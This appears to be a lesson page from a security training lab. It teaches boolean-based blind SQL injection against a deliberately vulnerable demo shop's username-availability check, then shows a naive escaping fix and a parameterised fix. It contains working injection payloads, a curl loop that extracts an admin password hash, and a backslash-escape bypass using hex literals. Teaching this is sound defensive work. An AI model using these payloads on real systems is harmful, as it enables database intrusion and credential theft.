---
id: sqli-boolean-blind
category: A03
vulnerability: SQL injection
title: Is this username free? One bit at a time
target: shop
entry: register
modes: vulnerable, naive, fixed
order: 40
cwe: CWE-89
severity: 4
severity_reason: Reads the whole database one bit at a time; slow but complete
guide-1-field: customer
guide-1-submit: default
guide-2-field: customer
guide-2-submit: default
guide-3-field: customer
guide-3-submit: default
guide-4-field: customer
guide-4-submit: default
guide-6-field: customer
guide-6-submit: default
guide-7-field: customer
guide-7-submit: default
guide-8-field: customer
guide-8-submit: default
guide-1-why: The `'` ends the username string, and `AND '1'='1` borrows the query's own closing quote. The condition is true, so the row for `erik.lund` is still found: "Already taken."
guide-2-why: `'1'='2'` is false, so no row matches: "Available." The page now answers true or false for any condition we add.
guide-3-why: `substring(password_hash,1,1)='f'` asks whether the hash's first character is `f`; `-- -` comments out the closing quote. "Taken" means yes.
guide-4-why: The same question with `0`: "Available" means no. One question per guess, at most sixteen per hex character.
guide-5-why: The loop asks for us: for each position it tries every hex digit and prints the one the page calls taken, so the hash grows on screen one character at a time while the trace strip fills with its queries.
guide-6-why: The naive fix escapes every `'` as `\'`, so the whole text is one username nobody has: "Available", even though `erik.lund` exists.
guide-7-why: The shop turns our `\'` into `\\'`: an escaped backslash, then a quote that ends the string. The rest needs no quotes: `0x61646d696e` is `admin` and `0x66` is `f`, written in hex.
guide-8-why: Fixed binds the name as a parameter, so the backslash, the quote and the `OR` are only characters of a username nobody has: "Available".
summary-vulnerability: The username check pastes the name into its SQL, and the page's "taken" or "available" answer is a yes-or-no oracle for any condition.
summary-exploit: A loop asks sixteen questions per position about `substring(password_hash,i,1)` and reads the admin's hash start, `fa19d0b2`, from the answers.
summary-fix: `db.execute` binds the name as a value, so quotes, `AND` and `--` are only characters of a name nobody has.
guide-5-highlight: fa19d0b2
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html
source: shop/src/variants/sqli-boolean-blind
---

## What

The Nordvik shop has a **Sign up** page. Before you register, it checks whether the username you
want is free, and answers with exactly two sentences: "That username is already taken." or "That
username is available." Nothing else is printed: no rows, no errors, no database messages.

That is still enough. The query behind the check is built by pasting the username into SQL, so an
attacker can ask the database *any* yes/no question and read the answer from those two sentences.
One question gives one bit; asked a few hundred times, the bits spell out the admin's password
hash. This is **boolean-based blind SQL injection**.

## Demo

**1. Vulnerable.** Type `erik.lund` in *Choose a customer name* and press Check: taken. Type `nobody.here`:
available. Now make the username a *question*. The first condition is true, so the row for
`erik.lund` is still found:

```victim
erik.lund' AND '1'='1
```

"Already taken." The second is false, so no row matches:

```victim
erik.lund' AND '1'='2
```

"Available." The page now answers true or false for any condition we put after the `AND`. Ask about
the admin's password hash: does its first character equal `f`?

```victim
admin' AND substring(password_hash,1,1)='f' -- -
```

Taken: yes. And `0`?

```victim
admin' AND substring(password_hash,1,1)='0' -- -
```

Available: no. Sixteen possible characters, so at most sixteen questions per character; `char(32)`
means 32 characters.

**2. The same attack from the attacker box.** A loop asks the questions for us: for each of the
first eight positions it tries every hex digit and prints the one the page calls "taken". Watch the
trace strip while it runs: every question is one query, up to sixteen per character.

```attacker-terminal
for i in $(seq 1 8); do for c in 0 1 2 3 4 5 6 7 8 9 a b c d e f; do curl -s -G http://shop:3000/v/sqli-boolean-blind/vulnerable/register --data-urlencode "customer=admin' AND substring(password_hash,$i,1)='$c' -- -" | grep -q 'already taken' && { printf %s "$c"; break; }; done; done; echo
```

The hash grows one character at a time, `f`, `fa`, `fa1` …, up to `fa19d0b2`, the start of the
admin's hash from the earlier lessons. (Change `seq 1 8` to `seq 1 32` for the whole hash.)

**3. Naive fix.** Switch to *Naive fix* (press `2`) and try the true condition again:

```victim
erik.lund' AND '1'='1
```

"Available" even though `erik.lund` exists: the shop now escapes every `'` as `\'`, so the whole
text is one username nobody has. The question can no longer be asked. But the escape character
itself is not escaped. A backslash in front of the quote turns the shop's `\'` into `\\'`: an
escaped backslash, then a quote that ends the string. The rest of the question needs no quotes, because
MySQL takes text written in hex: `0x61646d696e` is `admin` and `0x66` is `f`.

```victim
x\' OR substring((SELECT password_hash FROM users WHERE username=0x61646d696e),1,1)=0x66 -- -
```

"Already taken": the first character is an `f`. The shop built this query (the trace strip shows it):

```sql
SELECT 1 FROM users WHERE username = 'x\\' OR substring((SELECT password_hash FROM users WHERE username=0x61646d696e),1,1)=0x66 -- -'
```

With `0x30` (a `0`) it says "available": the oracle is back.

**4. Fixed.** Switch to *Fixed* (press `3`) and ask the backslash question again:

```victim
x\' OR substring((SELECT password_hash FROM users WHERE username=0x61646d696e),1,1)=0x66 -- -
```

"Available": every payload is just a username nobody has, and `erik.lund` is still taken.

## Why

This is the line in `vulnerable.ts` that builds the query:

```ts
const sql = `SELECT 1 FROM users WHERE username = '${name}'`;
```

With `admin' AND substring(password_hash,1,1)='f' -- -`, the database receives:

```sql
SELECT 1 FROM users WHERE username = 'admin' AND substring(password_hash,1,1)='f' -- -'
```

- The page only tests whether a row came back. That one bit (a row, or no row) is the oracle:
  the attacker's condition decides which of the two sentences is printed.
- `substring(password_hash, i, 1)` picks one character of the hash, and `ascii(…)` turns it into a
  number, so a comparison like `=102` or `> 100` can also be used. With numbers, a binary search
  needs about seven questions per character instead of sixteen.
- A database error is shown as "available", which hides the error but not the injection: a broken
  query and a false condition look the same, and a working one is still readable.
- Nothing was printed except two fixed sentences, and the secret still leaked. Hiding the output
  slows the attacker down; it does not remove the flaw.

## Fix

One change, in `fixed.ts`:

```ts
const SQL = "SELECT 1 FROM users WHERE username = ?";
const [rows] = await db.execute(SQL, [name]);
```

- **Bind the value.** The username is sent apart from the query text, so quotes, `AND` and `--`
  in it are only characters of a name that does not exist.

**Why the naive fix failed.** It escaped by hand, and hand-made escaping misses cases:

- the escape character itself: a `\` in the input swallows the `\` the shop adds, which frees the quote;
- the character set and SQL mode of the connection decide what counts as a quote or an escape, and
  the shop's code does not know them: `\'` only works as an escape because the server is *not* in
  `NO_BACKSLASH_ESCAPES` mode. In that mode a backslash is an ordinary character and the shop's
  `\'` no longer escapes anything, so the naive escaping silently depends on a server setting;
- in a numeric context (`WHERE id = ${id}`) there is no quote to escape at all.

Never escape by hand; bind. An aside: a page that shows nothing at all can still be read through
time. MySQL's `SLEEP()` makes the answer arrive late instead of different, which a later lesson does by hand.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- A page that only says "taken" or "available" is still an oracle: one yes/no answer, asked often
  enough, reads the whole database.
- Hiding errors and output is not a fix. Bind every value as a parameter.
- Don't escape quotes by hand: the escape character, the character set and numeric contexts break it.
- Weakness: [CWE-89: Improper Neutralization of Special Elements used in an SQL Command](https://cwe.mitre.org/data/definitions/89.html).
- Further reading: the [OWASP SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html).
